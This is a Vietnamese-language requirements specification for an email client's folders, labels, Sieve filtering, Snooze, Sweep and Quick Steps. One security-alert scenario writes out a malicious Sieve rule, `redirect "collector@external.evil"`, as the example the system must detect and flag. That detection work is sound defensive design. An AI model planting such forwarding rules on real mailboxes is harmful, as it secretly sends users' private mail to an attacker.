# Folders, Labels, and Rules Specification

## Purpose

Đặc tả quản lý cây thư mục hai chiều, mô hình nhãn và ghim tuân thủ chuẩn giao thức trên JMAP/Gmail/IMAP, hệ thống bộ lọc Rule AST biên dịch Sieve kèm client fallback, cảnh báo quy tắc chuyển tiếp ra ngoài, tạm ẩn thư (`Snooze`), dọn thư hàng loạt (`Sweep`) và chuỗi thao tác một nút (`Quick Steps`).

## ADDED Requirements

### Requirement: Folder Hierarchy and Two-Way Synchronization
`[MVP]` Hệ thống SHALL hỗ trợ hiển thị, tạo, đổi tên, di chuyển và xóa thư mục (Mailbox) đồng bộ hai chiều với máy chủ theo chuẩn JMAP Mailbox và IMAP4rev1 (RFC 6154 Special-Use, RFC 6851 MOVE).

#### Scenario: Di chuyển email giữa hai thư mục trên Stalwart JMAP
- **GIVEN** một email đang nằm trong thư mục `Inbox` trên tài khoản Stalwart
- **WHEN** người dùng di chuyển email đó sang thư mục `Dự án`
- **THEN** hệ thống SHALL gửi cập nhật patch chỉ thay đổi `mailboxIds` nguồn và đích (`mailboxIds/<from>: null`, `mailboxIds/<to>: true`)
- **AND** các nhãn/mailbox khác mà thiết bị khác gắn thêm trên email đó MUST NOT bị ghi đè mất

#### Scenario: Tạo, đổi tên và xóa thư mục đồng bộ hai chiều
- **GIVEN** tài khoản đang kết nối tới Stalwart JMAP hoặc máy chủ IMAP
- **WHEN** người dùng tạo thư mục `"Khách hàng"`, đổi tên thành `"Khách hàng 2026"` và sau đó xóa thư mục trống đó
- **THEN** từng thao tác tạo, đổi tên và xóa SHALL được đồng bộ lên máy chủ và phản ánh nhất quán về cây thư mục cục bộ
- **AND** hệ thống MUST từ chối xóa các thư mục hệ thống có vai trò đặc biệt (`Inbox`, `Sent`, `Drafts`, `Trash`, `Junk`)

### Requirement: Protocol-Compliant Label and Keyword Management
`[MVP]` Hệ thống SHALL quản lý nhãn người dùng (hỗ trợ tên hiển thị Unicode) phù hợp với năng lực từng nhà cung cấp: dùng đa thư mục (`mailboxIds`) trên Stalwart JMAP, dùng `X-GM-LABELS` trên Gmail, và ánh xạ sang keyword ASCII hợp lệ (`vm-label-<slug>` kèm bảng tên hiển thị) trên IMAP tiêu chuẩn; trường `keywords` của JMAP/IMAP MUST chỉ chứa chuỗi ASCII hợp lệ theo RFC 8621/RFC 9051.

#### Scenario: Gắn nhãn Unicode trên tài khoản Stalwart JMAP, Gmail và IMAP thường
- **GIVEN** người dùng có một tài khoản Stalwart (JMAP), một tài khoản Gmail (IMAP) và một tài khoản IMAP tiêu chuẩn
- **WHEN** người dùng gắn nhãn `"Quan trọng"` cho một email trên từng tài khoản
- **THEN** trên Stalwart, hệ thống SHALL gắn email vào mailbox nhãn tương ứng qua patch `mailboxIds` (không đưa chuỗi Unicode có dấu/khoảng trắng trực tiếp vào `keywords`)
- **AND** trên Gmail, hệ thống SHALL đồng bộ nhãn qua `X-GM-LABELS` mà không làm hỏng các cờ sẵn có khác
- **AND** trên IMAP thường, hệ thống SHALL ánh xạ `"Quan trọng"` sang keyword ASCII hợp lệ (`vm-label-quan-trong`) và lưu tên hiển thị tương ứng

### Requirement: Server-Side Sieve Filtering on Stalwart
`[MVP]` Đối với tài khoản có năng lực Sieve (`capabilities.sieve == true`), hệ thống SHALL biên dịch từ Rule AST thống nhất thành kịch bản Sieve hợp lệ (RFC 5228) sử dụng `:mailboxid` (RFC 9042) và quản lý qua cơ chế `include` (RFC 6609) trên server (JMAP Sieve RFC 9661 hoặc ManageSieve RFC 5804) để không ghi đè kịch bản sẵn có của người dùng.

#### Scenario: Tạo bộ lọc phân loại thư mà không ghi đè kịch bản vacation sẵn có
- **GIVEN** tài khoản Stalwart đã có sẵn kịch bản nghỉ phép (`vacation`) đang hoạt động và người dùng tạo quy tắc *"Nếu From chứa `billing@vendor.com` thì chuyển vào thư mục `Hóa đơn` và gắn nhãn `Tài chính`"*
- **WHEN** người dùng lưu bộ lọc
- **THEN** hệ thống SHALL sinh kịch bản Sieve con riêng sử dụng `:mailboxid` của thư mục `Hóa đơn` và tích hợp qua `include` (RFC 6609) mà MUST NOT ghi đè hay tắt kịch bản `vacation` có sẵn
- **AND** khi thư mục `Hóa đơn` được đổi tên sau này, quy tắc vẫn hoạt động chính xác theo `:mailboxid`

### Requirement: Client-Side Rules Fallback for External Accounts
`[MVP]` Đối với các tài khoản không hỗ trợ Sieve (`capabilities.sieve == false`), hệ thống SHALL thực thi cùng Rule AST tại client chỉ trên các thư mới nhận vượt mốc high-water mark trong `Inbox`, giới hạn chỉ cho phép hành động idempotent (di chuyển, gắn nhãn, đánh dấu đã đọc, gắn cờ; cấm tự động chuyển tiếp ở client) và giới hạn thời gian đánh giá tối đa 200 ms cho mỗi thư.

#### Scenario: Chạy bộ lọc idempotent ở client cho tài khoản Gmail
- **GIVEN** người dùng thiết lập quy tắc *"Nếu tiêu đề chứa `[Newsletter]` thì đánh dấu đã đọc và chuyển sang thư mục `Đọc sau`"* trên tài khoản Gmail
- **WHEN** phiên đồng bộ tải về một email mới trong `Inbox` có tiêu đề `"[Newsletter] Tuần 48"` (vượt mốc high-water mark)
- **THEN** hệ thống SHALL thực thi các hành động của quy tắc tại client trong giới hạn 200 ms/thư và đưa thao tác vào hàng đợi `pending-ops` để đồng bộ lên server
- **AND** các thư cũ đã tồn tại trước khi tạo quy tắc MUST NOT bị tự động chạy lại ngoài ý muốn, và nếu vượt giới hạn 200 ms, hệ thống SHALL bỏ qua quy tắc đó cho thư hiện tại mà không làm mất thư

### Requirement: External Forwarding Rule Security Alert
`[Beta]` Hệ thống SHALL giám sát cả các quy tắc người dùng tạo tại ứng dụng lẫn kịch bản Sieve đồng bộ từ máy chủ và MUST phát sinh cảnh báo bảo mật mức cao (`ExternalForwardingDetected`) ngay khi phát hiện một quy tắc chuyển tiếp tự động (`redirect` / `Forward`) mới trỏ tới địa chỉ nằm ngoài danh sách tên miền tổ chức của tài khoản.

#### Scenario: Phát hiện quy tắc chuyển tiếp trái phép ra tên miền bên ngoài trên server
- **GIVEN** tài khoản `nhanvien@company.example` có tên miền tổ chức `company.example` và một phiên đăng nhập lạ trên webmail vừa chèn lệnh Sieve `redirect "collector@external.evil"`
- **WHEN** ứng dụng đồng bộ và kiểm tra kịch bản Sieve đang hoạt động trên máy chủ
- **THEN** hệ thống SHALL phát hiện đích chuyển tiếp mới ngoài tên miền tổ chức so với mốc đã xác nhận trước đó
- **AND** hệ thống SHALL phát sự kiện cảnh báo bảo mật mức cao `ExternalForwardingDetected` nêu rõ địa chỉ đích `collector@external.evil` kèm tùy chọn vô hiệu hóa ngay quy tắc đó

### Requirement: Message Snooze Until Scheduled Wake Time
`[Beta]` Hệ thống SHALL cho phép người dùng tạm ẩn một email hoặc hội thoại tới một thời điểm hẹn trước (`wake_at`), gỡ thư khỏi `Inbox` trong thời gian tạm ẩn và tự động đưa thư quay lại đầu `Inbox` kèm thông báo khi tới (hoặc vượt quá) mốc `wake_at`, kể cả sau khi ứng dụng đóng mở lại.

#### Scenario: Tạm ẩn thư tới sáng hôm sau và đánh thức đúng giờ
- **GIVEN** người dùng chọn `Snooze` một email trong `Inbox` tới `08:00` ngày hôm sau
- **WHEN** thao tác Snooze được lưu và ứng dụng khởi động lại vào lúc `08:05` ngày hôm sau
- **THEN** trong thời gian trước `08:00`, email đó SHALL rời khỏi `Inbox` và nằm trong danh sách `Snoozed`
- **AND** khi đồng hồ vượt qua `08:00`, hệ thống SHALL tự động đưa email trở lại `Inbox`, gỡ trạng thái `vm-snoozed` và phát sự kiện `SnoozeWokeUp`

### Requirement: Sweep and Quick Steps Automation
`[GA]` Hệ thống SHALL cung cấp chức năng **Sweep** để dọn hàng loạt thư theo địa chỉ người gửi (chuyển hết hiện tại, chuyển hiện tại + tạo rule tương lai, chỉ giữ thư mới nhất, hoặc giữ thư trong N ngày gần nhất) và **Quick Steps** cho phép người dùng định nghĩa và chạy chuỗi nhiều hành động tuần tự chỉ bằng một lần kích hoạt.

#### Scenario: Dọn thư theo người gửi bằng Sweep giữ lại thư mới nhất
- **GIVEN** thư mục `Inbox` có 5 email từ `promo@shop.example` ở các ngày khác nhau
- **WHEN** người dùng chạy lệnh `Sweep` với chế độ *"Chỉ giữ lại thư mới nhất, chuyển phần còn lại vào Trash"*
- **THEN** hệ thống SHALL giữ nguyên email có thời gian nhận mới nhất trong `Inbox` và chuyển 4 email cũ hơn vào `Trash` qua hàng đợi `pending-ops`

#### Scenario: Chạy chuỗi thao tác một nút bằng Quick Steps
- **GIVEN** người dùng đã tạo Quick Step *"Hoàn tất báo cáo"* gồm 3 bước: gắn nhãn `"Đã xử lý"`, đánh dấu đã đọc (`$seen`), và chuyển vào thư mục `Archive`
- **WHEN** người dùng kích hoạt Quick Step đó trên một email trong `Inbox`
- **THEN** hệ thống SHALL áp dụng cả 3 thao tác nhất quán trên bản ghi cục bộ và đưa toàn bộ thao tác tương ứng vào `pending-ops` để đồng bộ lên server
